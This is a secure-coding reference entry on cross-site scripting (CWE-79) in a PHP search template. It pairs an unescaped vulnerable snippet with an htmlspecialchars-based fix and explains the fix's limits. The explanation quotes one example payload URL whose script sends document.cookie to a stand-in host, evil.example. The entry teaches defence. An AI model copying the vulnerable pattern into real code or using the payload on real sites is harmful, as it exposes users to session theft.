<!--
Tested with PHP 8.3.6 (built-in server): the vulnerable page returns the <script> payload intact in both places; the secure page returns it as entities.
Sources:
  https://www.php.net/manual/en/function.htmlspecialchars.php (flags; default changed in 8.1)
  https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html
-->
# CWE-79
applicability: native
context: Plain PHP template

## Vulnerable
```php
<?php $q = $_GET['q'] ?? ''; ?>
<form action="/search.php">
>>>   <input name="q" value="<?= $q ?>">
</form>
>>> <p>No results for <?= $q ?></p>
```

## Secure
```php
<?php
function e(string $text): string
{
+++     return htmlspecialchars($text, ENT_QUOTES | ENT_SUBSTITUTE, 'UTF-8');
}

$q = $_GET['q'] ?? '';
?>
<form action="/search.php">
+++   <input name="q" value="<?= e($q) ?>">
</form>
+++ <p>No results for <?= e($q) ?></p>
```

## Why
`<?= $q ?>` prints the value exactly as it arrived. A link to `/search.php?q="><script>fetch('https://evil.example/?c='+document.cookie)</script>` closes the `value` attribute and the `input` tag, and the script runs in the browser of whoever clicks it. The paragraph below repeats the mistake, and there the attacker doesn't even need the quote.

## Fix
`htmlspecialchars` turns `<`, `>`, `&`, `"` and `'` into entities, so the browser shows the payload as text. Pass the flags explicitly: before PHP 8.1 the default left `'` alone, which breaks single-quoted attributes. It only fits HTML text and quoted attributes. A `javascript:` link survives it, and `<script>` blocks need `json_encode` with `JSON_HEX_TAG`. Better still, use a template engine that escapes by default: `{{ $q }}` in Blade or `{{ q }}` in Twig, and keep user data away from `{!! !!}` and `|raw`.
